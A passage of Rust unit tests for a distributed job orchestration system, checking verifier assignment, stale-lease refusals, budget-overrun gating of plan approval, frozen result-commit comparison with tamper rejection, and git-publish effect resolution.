    h.complete_and_stop(&a1, "man-mac", 2);
    let vj = h
        .state
        .unified
        .jobs
        .values()
        .find(|j| j.kind == JobKind::NodeVerify && j.task.as_deref() == Some("t-r3-mac"))
        .unwrap()
        .clone();
    assert_eq!(
        vj.state,
        JobState::Queued,
        "non-Mac host advertising xcode MUST NOT be assigned mac_only job"
    );

    // 3. Bring real Mac verifier r3 (`is_mac = true`) online -> NodeVerify assigns to r3!
    h.bind_host("r3", "h3", true, true);
    h.heartbeat("r3", &["xcode"], 2);
    let vj = h.state.unified.jobs[&vj.assignment_id].clone();
    assert_eq!(vj.state, JobState::Assigned);
    assert_eq!(vj.verifier_device, "r3");
    let d_claim = h.apply_input(Input::Job {
        from: Harness::id("r3"),
        assignment_id: vj.assignment_id.clone(),
        job_gen: vj.job_gen,
        message: JobMessage::Claim,
    });
    assert!(d_claim.refused.is_none());

    // 4. Fail-closed capability evidence: let r3's heartbeat expire while its job lease is STILL valid
    //    (`heartbeat_timeout_ms < lease_ttl_ms`) -> first Report MUST fail with StaleLease & seal!
    let hb_timeout = h.state.ws().limits.heartbeat_timeout_ms;
    assert!(hb_timeout < h.state.ws().limits.lease_ttl_ms);
    h.advance_ms(hb_timeout + 1);
    let rep_result = JobResult {
        passed: true,
        exit_code: 0,
        result_digest: sha256(b"mac-ok"),
        log_object_sha256: sha256(b"mac-log"),
        result_commit: "commit-man-mac".into(),
        composed_bundle_sha256: [0; 32],
        candidate: None,
        cost_units: 0,
    };
    let d_offline_rep = h.apply_input(Input::Job {
        from: Harness::id("r3"),
        assignment_id: vj.assignment_id.clone(),
        job_gen: vj.job_gen,
        message: JobMessage::Report {
            result: Box::new(rep_result.clone()),
            evidence: ProcessEvidence::Stopped,
        },
    });
    assert_eq!(
        d_offline_rep.refused.as_ref().map(|r| r.code),
        Some(ErrorCode::StaleLease),
        "losing live heartbeat/capability evidence must fail-closed on first report"
    );
    assert_eq!(h.state.unified.jobs[&vj.assignment_id].state, JobState::StopPending);

    // Release sealed job and bring r3 online -> second assignment reports cleanly while online,
    // AND idempotent replay of that committed receipt STILL succeeds even after r3 goes offline!
    h.apply_input(Input::Job {
        from: Harness::id("r3"),
        assignment_id: vj.assignment_id.clone(),
        job_gen: vj.job_gen,
        message: JobMessage::Release { evidence: ProcessEvidence::Stopped },
    });
    h.heartbeat("r3", &["xcode"], 2);
    let vj2 = h
        .state
        .unified
        .jobs
        .values()
        .find(|j| j.kind == JobKind::NodeVerify && j.task.as_deref() == Some("t-r3-mac") && j.job_gen == 2)
        .unwrap()
        .clone();
    assert_eq!(vj2.state, JobState::Assigned);
    h.apply_input(Input::Job {
        from: Harness::id("r3"),
        assignment_id: vj2.assignment_id.clone(),
        job_gen: vj2.job_gen,
        message: JobMessage::Claim,
    });
    let d_ok = h.apply_input(Input::Job {
        from: Harness::id("r3"),
        assignment_id: vj2.assignment_id.clone(),
        job_gen: vj2.job_gen,
        message: JobMessage::Report {
            result: Box::new(rep_result.clone()),
            evidence: ProcessEvidence::Stopped,
        },
    });
    assert!(d_ok.refused.is_none());
    // Now r3 goes offline -> idempotent replay of identical committed receipt MUST still succeed!
    h.advance_ms(hb_timeout + 1);
    let d_replay = h.apply_input(Input::Job {
        from: Harness::id("r3"),
        assignment_id: vj2.assignment_id.clone(),
        job_gen: vj2.job_gen,
        message: JobMessage::Report { result: Box::new(rep_result), evidence: ProcessEvidence::Stopped },
    });
    assert!(d_replay.refused.is_none(), "idempotent receipt replay must be preserved");
}

#[test]
fn astra_r3_p0_5_budget_gates_replan_decide_plan_and_defers_overrun_node_verify() {
    let mut h = Harness::new(vec![
        dev("op", &all_roles()),
        dev("r1", &[Role::Read, Role::Execute]),
        dev("r2", &[Role::Read, Role::Execute]),
    ]);
    let mut pol = default_policy(&["r1", "r2"]);
    pol.verify_job_budget_units = 5;
    h.configure_policy_and_repo(pol, "r2");
    h.bind_host("r1", "h1", false, true);
    h.bind_host("r2", "h2", false, true);
    h.heartbeat("r1", &[], 4);
    h.heartbeat("r2", &[], 4);

    // Part A: NodeVerify report triggering cost overrun (9 > 5) persists receipt + freeze and
    // DEFERS task advancement until reconciled, then advances ONCE!
    h.apply_input(Input::SubmitTask {
        from: Harness::id("op"),
        command_id: "r3-5-t".into(),
        spec: Box::new(standalone_spec("t-r3-5", "src/ovr5.rs", 25, false)),
    });
    let a1 = h.start_active_attempt("t-r3-5");
    h.complete_and_stop(&a1, "man-r3-5", 2);
    let vj = h
        .state
        .unified
        .jobs
        .values()
        .find(|j| j.kind == JobKind::NodeVerify && j.task.as_deref() == Some("t-r3-5"))
        .unwrap()
        .clone();
    assert_eq!(vj.state, JobState::Assigned);
    h.apply_input(Input::Job {
        from: Harness::id(&vj.verifier_device),
        assignment_id: vj.assignment_id.clone(),
        job_gen: vj.job_gen,
        message: JobMessage::Claim,
    });
    let d_ovr = h.apply_input(Input::Job {
        from: Harness::id(&vj.verifier_device),
        assignment_id: vj.assignment_id.clone(),
        job_gen: vj.job_gen,
        message: JobMessage::Report {
            result: Box::new(JobResult {
                passed: true,
                exit_code: 0,
                result_digest: sha256(b"ovr-ok"),
                log_object_sha256: sha256(b"ovr-log"),
                result_commit: "commit-man-r3-5".into(),
                composed_bundle_sha256: [0; 32],
                candidate: None,
                cost_units: 9, // Overrun against grant 5!
            }),
            evidence: ProcessEvidence::Stopped,
        },
    });
    assert!(d_ovr.refused.is_none());
    assert!(h.state.unified.jobs[&vj.assignment_id].receipt.is_some());
    assert!(h.state.unified.budget.holder_cost_unknown(&vj.assignment_id));
    // Task MUST stay Verifying (NOT Succeeded!) while overrun is unresolved!
    assert_eq!(h.state.tasks["t-r3-5"].state, TaskState::Verifying);
    assert!(h.state.unified.publishes.is_empty());

    h.apply_input(Input::Tick);
    assert_eq!(h.state.tasks["t-r3-5"].state, TaskState::Verifying);

    let reconcile = |command_id: &str| Input::ResolveCost {
        from: Harness::id("op"),
        command_id: command_id.into(),
        attempt: vj.assignment_id.clone(),
        request_id: String::new(),
        units: 5,
    };
    let budget_before = h.state.unified.budget.clone();
    h.state.unified.tasks.get_mut("t-r3-5").unwrap().bound_attempt.clear();
    let refused = h.apply_input(reconcile("rc-r3-5-unbound"));
    assert_eq!(refused.refused.map(|r| r.code), Some(ErrorCode::ResultUnknown));
    assert!(h.state.unified.budget.holder_cost_unknown(&vj.assignment_id));
    assert!(h.state.unified.budget.parent_has_cost_unknown(&vj.parent_budget));
    assert_eq!(h.state.unified.budget, budget_before);
    h.apply_input(Input::Tick);
    assert_eq!(h.state.tasks["t-r3-5"].state, TaskState::Verifying);
    assert!(h.state.unified.publishes.is_empty());

    // Once the authoritative binding is restored, deferred verification advances only once.
    h.state.unified.tasks.get_mut("t-r3-5").unwrap().bound_attempt = a1.attempt.clone();
    let d_rec = h.apply_input(reconcile("rc-r3-5-restored"));
    assert!(d_rec.refused.is_none());
    assert_eq!(h.state.tasks["t-r3-5"].state, TaskState::Succeeded);
    assert_eq!(h.state.unified.publishes.len(), 1);
    let rev_after = h.state.tasks["t-r3-5"].rev;
    h.apply_input(Input::Tick);
    assert_eq!(h.state.tasks["t-r3-5"].rev, rev_after, "deferred advancement must happen only once");

    // Part B: Block TriggerReplan AND DecideGraphPlan while ANY allowance under parent budget is CostUnknown!
    let p = plan(vec![node_spec("a", &[], &["src/g5.rs"], "cargo-test", 20, &[])], 30, "cargo-test");
    h.cmd(
        "op",
        Kind::CreateGraph(v1::CreateGraph {
            graph_id: "g-r3-5".into(),
            session: SESSION.into(),
            plan: Some(p),
        }),
    );
    let ta = h.state.unified.nodes_of("g-r3-5", 1)["a"].task.clone().unwrap();
    let aa = h.start_active_attempt(&ta);
    h.complete_and_stop(&aa, "man-g5", 2);
    let gvj = h
        .state
        .unified
        .jobs
        .values()
        .find(|j| j.kind == JobKind::NodeVerify && j.task.as_deref() == Some(&ta))
        .unwrap()
        .clone();
    h.apply_input(Input::Job {
        from: Harness::id(&gvj.verifier_device),
        assignment_id: gvj.assignment_id.clone(),
        job_gen: gvj.job_gen,
        message: JobMessage::Claim,
    });
    h.apply_input(Input::Job {
        from: Harness::id(&gvj.verifier_device),
        assignment_id: gvj.assignment_id.clone(),
        job_gen: gvj.job_gen,
        message: JobMessage::Report {
            result: Box::new(JobResult {
                passed: true,
                exit_code: 0,
                result_digest: sha256(b"g5-ok"),
                log_object_sha256: sha256(b"g5-log"),
                result_commit: "commit-man-g5".into(),
                composed_bundle_sha256: [0; 32],
                candidate: None,
                cost_units: 9,
            }),
            evidence: ProcessEvidence::Stopped,
        },
    });
    let g = h.state.unified.graphs["g-r3-5"].clone();
    let d_replan = h.cmd(
        "op",
        Kind::TriggerReplan(v1::TriggerReplan {
            graph_id: "g-r3-5".into(),
            graph_version: g.version,
            expected_rev: g.rev,
            reason: "retry with overrun".into(),
        }),
    );
    assert_eq!(error_of(&d_replan), Some(ErrorCode::VersionConflict));

    // Also verify DecideGraphPlan is blocked while parent budget has a CostUnknown allowance!
    let mut pol_ap = default_policy(&["r1", "r2"]);
    pol_ap.require_plan_approval = true;
    h.apply_input(Input::SetPolicy(Box::new(pol_ap)));
    h.apply_input(Input::StartLeadTurn {
        from: Harness::id("op"),
        command_id: "lead-r3-5".into(),
        turn: Box::new(LeadTurn {
            task: "t-lead-r3-5".into(),
            turn_id: "turn-r3-5".into(),
            session: SESSION.into(),
            buddy_id: "buddy-r3-5".into(),
            replan: false,
            input: "plan".into(),
            base: "base-sha-0".into(),
            needs: vec![],
            read_paths: vec![],
            engine: "codex".into(),
            model: "m1".into(),
            command_units: 50,
            turn_units: 10,
        }),
    });
    let lref = h.start_active_attempt("t-lead-r3-5");
    let lrunner = h.state.attempts[&lref.attempt].runner.clone();
    let lrev = h.state.tasks["t-lead-r3-5"].rev;
    let p_ap = plan(vec![node_spec("x", &[], &["src/x5.rs"], "cargo-test", 20, &[])], 20, "cargo-test");
    let payload = freeze_lead_outcome(&v1::LeadOutcome {
        outcome: Some(lead_outcome::Outcome::ProposeGraph(v1::ProposeGraph {
            graph_id: "g-r3-5-ap".into(),
            plan: Some(p_ap),
        })),
    })
    .unwrap();
    let d_lo = h.msg(
        &lrunner,
        Body::LeadOutcomeReport(v1::LeadOutcomeReport {
            binding: Some(v1::LeadOutcomeBinding {
                r#ref: Some(lref.clone()),
                turn_id: "turn-r3-5".into(),
                task_rev: lrev,
            }),
            payload,
        }),
    );
    assert!(error_of(&d_lo).is_none());
    // Lead's attempt closed Completed without cost proof -> CostUnknown under g-r3-5-ap's parent_budget!
    let gap = h.state.unified.graphs["g-r3-5-ap"].clone();
    assert_eq!(gap.status, GraphStatusProto::AwaitingPlanApproval);
    assert!(h.state.unified.budget.parent_has_cost_unknown(&gap.parent_budget));
    let ap = gap.approval.clone().unwrap();
    let d_dec_bad = h.cmd(
        "op",
        Kind::DecideGraphPlan(v1::DecideGraphPlan {
            graph_id: "g-r3-5-ap".into(),
            graph_version: ap.graph_version,
            plan_digest: ap.plan_digest.to_vec(),
            policy_generation: ap.policy_generation,
            expires_at_ms: ap.expires_at_ms,
            verdict: Verdict::Approve as i32,
        }),
    );
    assert_eq!(error_of(&d_dec_bad), Some(ErrorCode::VersionConflict));

    // Reconcile the Lead attempt's cost -> DecideGraphPlan now succeeds!
    h.apply_input(Input::ResolveCost {
        from: Harness::id("op"),
        command_id: "rc-lead-r3-5".into(),
        attempt: lref.attempt.clone(),
        request_id: String::new(),
        units: 2,
    });
    let d_dec_ok = h.cmd(
        "op",
        Kind::DecideGraphPlan(v1::DecideGraphPlan {
            graph_id: "g-r3-5-ap".into(),
            graph_version: ap.graph_version,
            plan_digest: ap.plan_digest.to_vec(),
            policy_generation: ap.policy_generation,
            expires_at_ms: ap.expires_at_ms,
            verdict: Verdict::Approve as i32,
        }),
    );
    assert!(error_of(&d_dec_ok).is_none());
    assert_eq!(h.state.unified.graphs["g-r3-5-ap"].status, GraphStatusProto::Running);
}

#[test]
fn astra_r3_p0_6_freeze_and_compare_expected_result_commit_across_lifecycle() {
    let mut h = Harness::new(vec![
        dev("op", &all_roles()),
        dev("r1", &[Role::Read, Role::Execute]),
        dev("r2", &[Role::Read, Role::Execute]),
        dev("r3", &[Role::Read, Role::Execute]),
    ]);
    h.configure_policy_and_repo(default_policy(&["r1", "r2", "r3"]), "r3");
    h.bind_host("r1", "h1", false, true);
    h.bind_host("r2", "h2", false, true);
    h.bind_host("r3", "h3", false, true);
    h.heartbeat("r1", &[], 4);
    h.heartbeat("r2", &[], 4);
    h.heartbeat("r3", &[], 4);

    // Part A: Standalone task with explicit BindTaskManifest -> mismatched result_commit rejected
    // at Report, and post-approval mutation to another non-empty SHA rejected at ConsumeAuthorization!
    h.apply_input(Input::SubmitTask {
        from: Harness::id("op"),
        command_id: "r3-6-sub".into(),
        spec: Box::new(standalone_spec("t-r3-6", "src/p6c.rs", 20, false)),
    });
    let a1 = h.start_active_attempt("t-r3-6");
    let d_bind = h.apply_input(Input::BindTaskManifest {
        task: "t-r3-6".into(),
        attempt: a1.attempt.clone(),
        manifest: "man-sha-6".into(),
        expected_result_commit: "git-oid-666".into(),
    });
    assert!(d_bind.refused.is_none());
    h.complete_and_stop(&a1, "man-sha-6", 2);

    let vj = h
        .state
        .unified
        .jobs
        .values()
        .find(|j| j.kind == JobKind::NodeVerify && j.task.as_deref() == Some("t-r3-6"))
        .unwrap()
        .clone();
    assert_eq!(vj.expected_result_commit, "git-oid-666");
    h.apply_input(Input::Job {
        from: Harness::id(&vj.verifier_device),
        assignment_id: vj.assignment_id.clone(),
        job_gen: vj.job_gen,
        message: JobMessage::Claim,
    });
    // Report with WRONG non-empty result_commit MUST be rejected!
    let d_wrong = h.apply_input(Input::Job {
        from: Harness::id(&vj.verifier_device),
        assignment_id: vj.assignment_id.clone(),
        job_gen: vj.job_gen,
        message: JobMessage::Report {
            result: Box::new(JobResult {
                passed: true,
                exit_code: 0,
                result_digest: sha256(b"r"),
                log_object_sha256: sha256(b"l"),
                result_commit: "git-oid-WRONG".into(),
                composed_bundle_sha256: [0; 32],
                candidate: None,
                cost_units: 0,
            }),
            evidence: ProcessEvidence::Stopped,
        },
    });
    assert_eq!(d_wrong.refused.as_ref().map(|r| r.code), Some(ErrorCode::InvalidMessage));

    // Report with EXACT expected_result_commit succeeds!
    let d_ok = h.apply_input(Input::Job {
        from: Harness::id(&vj.verifier_device),
        assignment_id: vj.assignment_id.clone(),
        job_gen: vj.job_gen,
        message: JobMessage::Report {
            result: Box::new(JobResult {
                passed: true,
                exit_code: 0,
                result_digest: sha256(b"r"),
                log_object_sha256: sha256(b"l"),
                result_commit: "git-oid-666".into(),
                composed_bundle_sha256: [0; 32],
                candidate: None,
                cost_units: 0,
            }),
            evidence: ProcessEvidence::Stopped,
        },
    });
    assert!(d_ok.refused.is_none());

    let bj = h
        .state
        .unified
        .jobs
        .values()
        .find(|j| j.kind == JobKind::BuildCandidate && j.task.as_deref() == Some("t-r3-6"))
        .unwrap()
        .assignment_id
        .clone();
    h.pass_job(
        &bj,
        Some(Candidate {
            integration_gen: 1,
            candidate_kind: "standalone_task".into(),
            candidate_sha: "cand-666".into(),
            bundle_sha256: sha256(b"b"),
            diff_object_sha256: sha256(b"d"),
            diff_complete: true,
            test_digest: sha256(b"t"),
            test_log_object_sha256: sha256(b"tl"),
            publish_ref: "refs/heads/wovra/t-r3-6".into(),
        }),
    );
    let eff = h.state.unified.effects.values().find(|e| e.kind == EffectKind::GitPublish).unwrap().clone();
    let ap = h.state.unified.approvals[eff.approval.as_ref().unwrap()].clone();
    h.cmd(
        "op",
        Kind::DecideV2(v1::DecideV2 {
            approval: ap.id.clone(),
            action_id: eff.action_id.clone(),
            kind: EffectKindV2::GitPublish as i32,
            params_digest: eff.params_digest.to_vec(),
            policy_generation: ap.policy_generation,
            expires_at_ms: ap.expires_at_ms,
            verification_trust: eff.trust as i32,
            verdict: Verdict::Approve as i32,
        }),
    );

    // Mutate NodeVerify receipt's result_commit to ANOTHER non-empty commit AFTER approval -> REJECTED!
    let mut tampered = h.state.clone();
    tampered.unified.jobs.get_mut(&vj.assignment_id).unwrap().receipt.as_mut().unwrap().result_commit =
        "git-oid-MUTATED".into();
    let d_tampered =
        tampered.decide(&Input::ConsumeAuthorization { action_id: eff.action_id.clone() }, h.now);
    assert_eq!(d_tampered.refused.as_ref().map(|r| r.code), Some(ErrorCode::VersionConflict));

    // Part B: Graph with reused node across replan v1 -> v2!
    let p = plan(
        vec![
            node_spec("a", &[], &["src/ga.rs"], "cargo-test", 15, &[]),
            node_spec("b", &["a"], &["src/gb.rs"], "cargo-test", 15, &[]),
        ],
        50,
        "cargo-test",
    );
    h.cmd(
        "op",
        Kind::CreateGraph(v1::CreateGraph {
            graph_id: "g-r3-6".into(),
            session: SESSION.into(),
            plan: Some(p),
        }),
    );
    let ta = h.state.unified.nodes_of("g-r3-6", 1)["a"].task.clone().unwrap();
    let aa = h.start_active_attempt(&ta);
    h.apply_input(Input::BindTaskManifest {
        task: ta.clone(),
        attempt: aa.attempt.clone(),
        manifest: "man-ga".into(),
        expected_result_commit: "oid-node-a".into(),
    });
    h.complete_and_stop(&aa, "man-ga", 2);
    let vja = h
        .state
        .unified
        .jobs
        .values()
        .find(|j| j.kind == JobKind::NodeVerify && j.task.as_deref() == Some(&ta))
        .unwrap()
        .assignment_id
        .clone();
    h.pass_job(&vja, None);

    let g1 = h.state.unified.graphs["g-r3-6"].clone();
    assert!(h.state.unified.nodes_of("g-r3-6", 1)["a"].accepted.is_some());
    let replan = Kind::TriggerReplan(v1::TriggerReplan {
        graph_id: "g-r3-6".into(),
        graph_version: g1.version,
        expected_rev: g1.rev,
        reason: "replan after a passed".into(),
    });
    let mut unbound = Harness { state: h.state.clone(), ..h };
    unbound.state.unified.tasks.get_mut(&ta).unwrap().bound_attempt.clear();
    let d = unbound.cmd("op", replan.clone());
    assert!(error_of(&d).is_none(), "{d:?}");
    let new_a = &unbound.state.unified.nodes_of("g-r3-6", 2)["a"];
    assert!(new_a.reused_from_task.is_none());
    assert!(new_a.accepted.is_none());

    h.cmd("op", replan);
    assert_eq!(
        h.state.unified.nodes_of("g-r3-6", 2)["a"].accepted.as_ref().unwrap().result_commit,
        "oid-node-a"
    );
    let tb = h.state.unified.nodes_of("g-r3-6", 2)["b"].task.clone().unwrap();
    let ab = h.start_active_attempt(&tb);
    h.complete_and_stop(&ab, "man-gb", 2);
    let vjb = h
        .state
        .unified
        .jobs
        .values()
        .find(|j| j.kind == JobKind::NodeVerify && j.task.as_deref() == Some(&tb))
        .unwrap()
        .assignment_id
        .clone();
    h.pass_job(&vjb, None);
    let gbj = h
        .state
        .unified
        .jobs
        .values()
        .find(|j| j.kind == JobKind::BuildCandidate && j.graph == Some(("g-r3-6".into(), 2)))
        .unwrap()
        .assignment_id
        .clone();
    h.pass_job(
        &gbj,
        Some(Candidate {
            integration_gen: h.state.unified.graphs["g-r3-6"].integration_gen,
            candidate_kind: "graph_integration".into(),
            candidate_sha: "cand-g6-v2".into(),
            bundle_sha256: sha256(b"bg"),
            diff_object_sha256: sha256(b"dg"),
            diff_complete: true,
            test_digest: sha256(b"tg"),
            test_log_object_sha256: sha256(b"tlg"),
            publish_ref: "refs/heads/wovra/g-r3-6".into(),
        }),
    );
    let gij = h
        .state
        .unified
        .jobs
        .values()
        .find(|j| j.kind == JobKind::IntegrateGraph && j.graph == Some(("g-r3-6".into(), 2)))
        .unwrap()
        .assignment_id
        .clone();
    h.pass_job(&gij, None);
    let geff = h
        .state
        .unified
        .effects
        .values()
        .find(|e| e.subject == EffectSubject::Graph("g-r3-6".into(), 2))
        .unwrap()
        .clone();
    let gap = h.state.unified.approvals[geff.approval.as_ref().unwrap()].clone();
    h.cmd(
        "op",
        Kind::DecideV2(v1::DecideV2 {
            approval: gap.id.clone(),
            action_id: geff.action_id.clone(),
            kind: EffectKindV2::GitPublish as i32,
            params_digest: geff.params_digest.to_vec(),
            policy_generation: gap.policy_generation,
            expires_at_ms: gap.expires_at_ms,
            verification_trust: geff.trust as i32,
            verdict: Verdict::Approve as i32,
        }),
    );

    // Mutate reused node `a`'s v1 NodeVerify receipt `result_commit` -> ConsumeAuthorization REJECTED!
    let mut tampered_g = h.state.clone();
    tampered_g.unified.jobs.get_mut(&vja).unwrap().receipt.as_mut().unwrap().result_commit =
        "oid-node-a-MUTATED".into();
    let d_tg = tampered_g.decide(&Input::ConsumeAuthorization { action_id: geff.action_id.clone() }, h.now);
    assert_eq!(d_tg.refused.as_ref().map(|r| r.code), Some(ErrorCode::VersionConflict));

    // Untampered graph publish consumes cleanly!
    let d_gok = h.apply_input(Input::ConsumeAuthorization { action_id: geff.action_id });
    assert!(d_gok.refused.is_none());
}

#[test]
fn astra_r3_p0_7_generic_resolve_effect_v2_rejected_for_git_publish() {
    let mut h = Harness::new(vec![
        dev("op", &all_roles()),
        dev("r1", &[Role::Read, Role::Execute]),
        dev("r2", &[Role::Read, Role::Execute]),
    ]);
    h.configure_policy_and_repo(default_policy(&["r1", "r2"]), "r2");
    h.bind_host("r1", "h1", false, true);
    h.bind_host("r2", "h2", false, true);
    h.heartbeat("r1", &[], 2);
    h.heartbeat("r2", &[], 2);

    h.apply_input(Input::SubmitTask {
        from: Harness::id("op"),
        command_id: "r3-7-sub".into(),
        spec: Box::new(standalone_spec("t-r3-7", "src/p7r3.rs", 20, false)),
    });
    let a1 = h.start_active_attempt("t-r3-7");
    h.complete_and_stop(&a1, "man-r3-7", 2);
    let vj = h
        .state
        .unified
        .jobs
        .values()
        .find(|j| j.kind == JobKind::NodeVerify && j.task.as_deref() == Some("t-r3-7"))
        .unwrap()
        .assignment_id
        .clone();
    h.pass_job(&vj, None);
    let bj = h
        .state
        .unified
        .jobs
        .values()
        .find(|j| j.kind == JobKind::BuildCandidate && j.task.as_deref() == Some("t-r3-7"))
        .unwrap()
        .assignment_id
        .clone();
    h.pass_job(
        &bj,
        Some(Candidate {
            integration_gen: 1,
            candidate_kind: "standalone_task".into(),
            candidate_sha: "sha-r3-7".into(),
            bundle_sha256: sha256(b"b7"),
            diff_object_sha256: sha256(b"d7"),
            diff_complete: true,
            test_digest: sha256(b"t7"),
            test_log_object_sha256: sha256(b"tl7"),
            publish_ref: "refs/heads/wovra/t-r3-7".into(),
        }),
    );

    let eff = h.state.unified.effects.values().find(|e| e.kind == EffectKind::GitPublish).unwrap().clone();
    let ap = h.state.unified.approvals[eff.approval.as_ref().unwrap()].clone();
    h.cmd(
        "op",
        Kind::DecideV2(v1::DecideV2 {
            approval: ap.id.clone(),
            action_id: eff.action_id.clone(),
            kind: EffectKindV2::GitPublish as i32,
            params_digest: eff.params_digest.to_vec(),
            policy_generation: ap.policy_generation,
            expires_at_ms: ap.expires_at_ms,
            verification_trust: eff.trust as i32,
            verdict: Verdict::Approve as i32,
        }),
    );
    h.apply_input(Input::ConsumeAuthorization { action_id: eff.action_id.clone() });
    let digest = binding_digest(&h.state.unified.effects[&eff.action_id]);
    h.apply_input(Input::PublishReceipt {
        from: Harness::id("r2"),
        action_id: eff.action_id.clone(),
        send_gen: 1,
        binding_digest: digest,
        outcome: RemoteOutcome::NoResponse,
    });
    assert_eq!(h.state.unified.effects[&eff.action_id].state, EffectState::Unknown);

    // Generic ResolveEffectV2(happened=true, receipt="operator note") MUST be REJECTED!
    let d_res_true = h.cmd(
        "op",
        Kind::ResolveEffectV2(v1::ResolveEffectV2 {
            action_id: eff.action_id.clone(),
            send_gen: 1,
            happened: true,
            receipt: "operator note".into(),
        }),
    );
    assert_eq!(error_of(&d_res_true), Some(ErrorCode::PermissionDenied));
    assert_eq!(h.state.unified.effects[&eff.action_id].state, EffectState::Unknown);

    // Generic ResolveEffectV2(happened=false) MUST ALSO be REJECTED for GitPublish!
    let d_res_false = h.cmd(
        "op",
        Kind::ResolveEffectV2(v1::ResolveEffectV2 {
            action_id: eff.action_id.clone(),
            send_gen: 1,
            happened: false,
            receipt: String::new(),
        }),
    );
    assert_eq!(error_of(&d_res_false), Some(ErrorCode::PermissionDenied));
    assert_eq!(h.state.unified.effects[&eff.action_id].state, EffectState::Unknown);

    // Only authenticated PublishProbe from frozen publisher r2 settles it!
    let d_probe = h.apply_input(Input::PublishProbe {
        from: Harness::id("r2"),
        action_id: eff.action_id.clone(),
        send_gen: 1,
        binding_digest: digest,
        publish_ref: "refs/heads/wovra/t-r3-7".into(),
        candidate_sha: "sha-r3-7".into(),
        outcome: ProbeOutcome::Found { receipt: "refs/heads/wovra/t-r3-7@sha-r3-7".into() },
    });
    assert!(d_probe.refused.is_none());
    assert_eq!(h.state.unified.effects[&eff.action_id].state, EffectState::Done);
}

#[test]
fn astra_r3_p0_9_revalidate_cached_upstream_hosts_against_originating_attempts() {
    let mut h = Harness::new(vec![
        dev("op", &all_roles()),
        dev("r1", &[Role::Read, Role::Execute]),
        dev("r2", &[Role::Read, Role::Execute]),
    ]);
    h.configure_policy_and_repo(default_policy(&["r1", "r2"]), "r2");
    h.bind_host("r1", "h1", false, true);
    // Initially r2 lacks history_access so NodeVerify runs while BuildCandidate stays Queued with cached upstream_hosts!
    h.apply_input(Input::BindHost(HostBinding {
        device: "r2".into(),
        host_id: "h2".into(),
        binding_gen: 1,
        is_mac: false,
        can_verify: true,
        history_access: false,
    }));
    h.heartbeat("r1", &[], 4);
    h.heartbeat("r2", &[], 4);

    // Part A: Standalone queued BuildCandidate has cached upstream_hosts = {"h1"}, then originating
    // attempt loses frozen provenance -> MUST NOT be assigned when r2 gains history_access!
    h.apply_input(Input::SubmitTask {
        from: Harness::id("op"),
        command_id: "r3-9-sub".into(),
        spec: Box::new(standalone_spec("t-r3-9", "src/p9r3.rs", 20, false)),
    });
    let a1 = h.start_active_attempt("t-r3-9");
    h.complete_and_stop(&a1, "man-r3-9", 2);
    let vj = h
        .state
        .unified
        .jobs
        .values()
        .find(|j| j.kind == JobKind::NodeVerify && j.task.as_deref() == Some("t-r3-9"))
        .unwrap()
        .assignment_id
        .clone();
    h.pass_job(&vj, None);
    let bj = h
        .state
        .unified
        .jobs
        .values()
        .find(|j| j.kind == JobKind::BuildCandidate && j.task.as_deref() == Some("t-r3-9"))
        .unwrap()
        .clone();
    assert_eq!(bj.state, JobState::Queued);
    assert!(bj.upstream_hosts.contains("h1"));

    // Clear frozen provenance on the originating attempt (keeping cached bj.upstream_hosts = {"h1"}!)
    let att = h.state.attempts.get_mut(&a1.attempt).unwrap();
    att.host_id.clear();
    att.host_binding_gen = 0;

    // Grant r2 history_access & heartbeat -> BuildCandidate MUST still NOT be assigned!
    h.apply_input(Input::BindHost(HostBinding {
        device: "r2".into(),
        host_id: "h2".into(),
        binding_gen: 2,
        is_mac: false,
        can_verify: true,
        history_access: true,
    }));
    h.heartbeat("r2", &[], 4);
    assert_eq!(
        h.state.unified.jobs[&bj.assignment_id].state,
        JobState::Queued,
        "queued BuildCandidate must revalidate originating attempt provenance instead of trusting cached upstream_hosts"
    );

    // Part B: Graph BuildCandidate queued with cached upstream_hosts -> missing originating attempt
    // provenance pauses graph cleanly instead of assigning!
    h.apply_input(Input::BindHost(HostBinding {
        device: "r2".into(),
        host_id: "h2".into(),
        binding_gen: 3,
        is_mac: false,
        can_verify: true,
        history_access: false,
    }));
    // Use r3 as initial precheck verifier with history_access so graph admits, then test queued job
    let mut h2 = Harness::new(vec![
        dev("op", &all_roles()),
        dev("r1", &[Role::Read, Role::Execute]),
        dev("r2", &[Role::Read, Role::Execute]),
    ]);
    h2.configure_policy_and_repo(default_policy(&["r1", "r2"]), "r2");
    h2.bind_host("r1", "h1", false, true);
    h2.bind_host("r2", "h2", false, true);
    h2.heartbeat("r1", &[], 4);
    h2.heartbeat("r2", &[], 4);

    let p = plan(vec![node_spec("a", &[], &["src/g9.rs"], "cargo-test", 20, &[])], 20, "cargo-test");
    h2.cmd(
        "op",
        Kind::CreateGraph(v1::CreateGraph {
            graph_id: "g-r3-9".into(),
            session: SESSION.into(),
            plan: Some(p),
        }),
    );
    let ta = h2.state.unified.nodes_of("g-r3-9", 1)["a"].task.clone().unwrap();
    let aa = h2.start_active_attempt(&ta);
    h2.complete_and_stop(&aa, "man-g9", 2);
    // Drop the independent verifier's history_access right before NodeVerify passes so graph BuildCandidate stays Queued!
    let vjg = h2
        .state
        .unified
        .jobs
        .values()
        .find(|j| j.kind == JobKind::NodeVerify && j.task.as_deref() == Some(&ta))
        .unwrap()
        .clone();
    let vdev = vjg.verifier_device.clone();
    let vhost = vjg.verifier_host.clone();
    h2.apply_input(Input::BindHost(HostBinding {
        device: vdev.clone(),
        host_id: vhost.clone(),
        binding_gen: 2,
        is_mac: false,
        can_verify: true,
        history_access: false,
    }));
    // Re-release sealed vjg so gen 2 passes on vdev (NodeVerify doesn't require history_access)
    h2.apply_input(Input::Job {
        from: Harness::id(&vdev),
        assignment_id: vjg.assignment_id.clone(),
        job_gen: vjg.job_gen,
        message: JobMessage::Release { evidence: ProcessEvidence::Stopped },
    });
    let vjg2 = h2
        .state
        .unified
        .jobs
        .values()
        .find(|j| j.kind == JobKind::NodeVerify && j.task.as_deref() == Some(&ta) && j.job_gen == 2)
        .unwrap()
        .assignment_id
        .clone();
    h2.pass_job(&vjg2, None);
    let gbj = h2
        .state
        .unified
        .jobs
        .values()
        .find(|j| j.kind == JobKind::BuildCandidate && j.graph == Some(("g-r3-9".into(), 1)))
        .unwrap()
        .clone();
    assert_eq!(gbj.state, JobState::Queued);
    assert!(!gbj.upstream_hosts.is_empty());

    // Clear originating attempt's frozen provenance -> restore verifier history_access -> MUST pause graph!
    let gatt = h2.state.attempts.get_mut(&aa.attempt).unwrap();
    gatt.host_id.clear();
    gatt.host_binding_gen = 0;
    h2.apply_input(Input::BindHost(HostBinding {
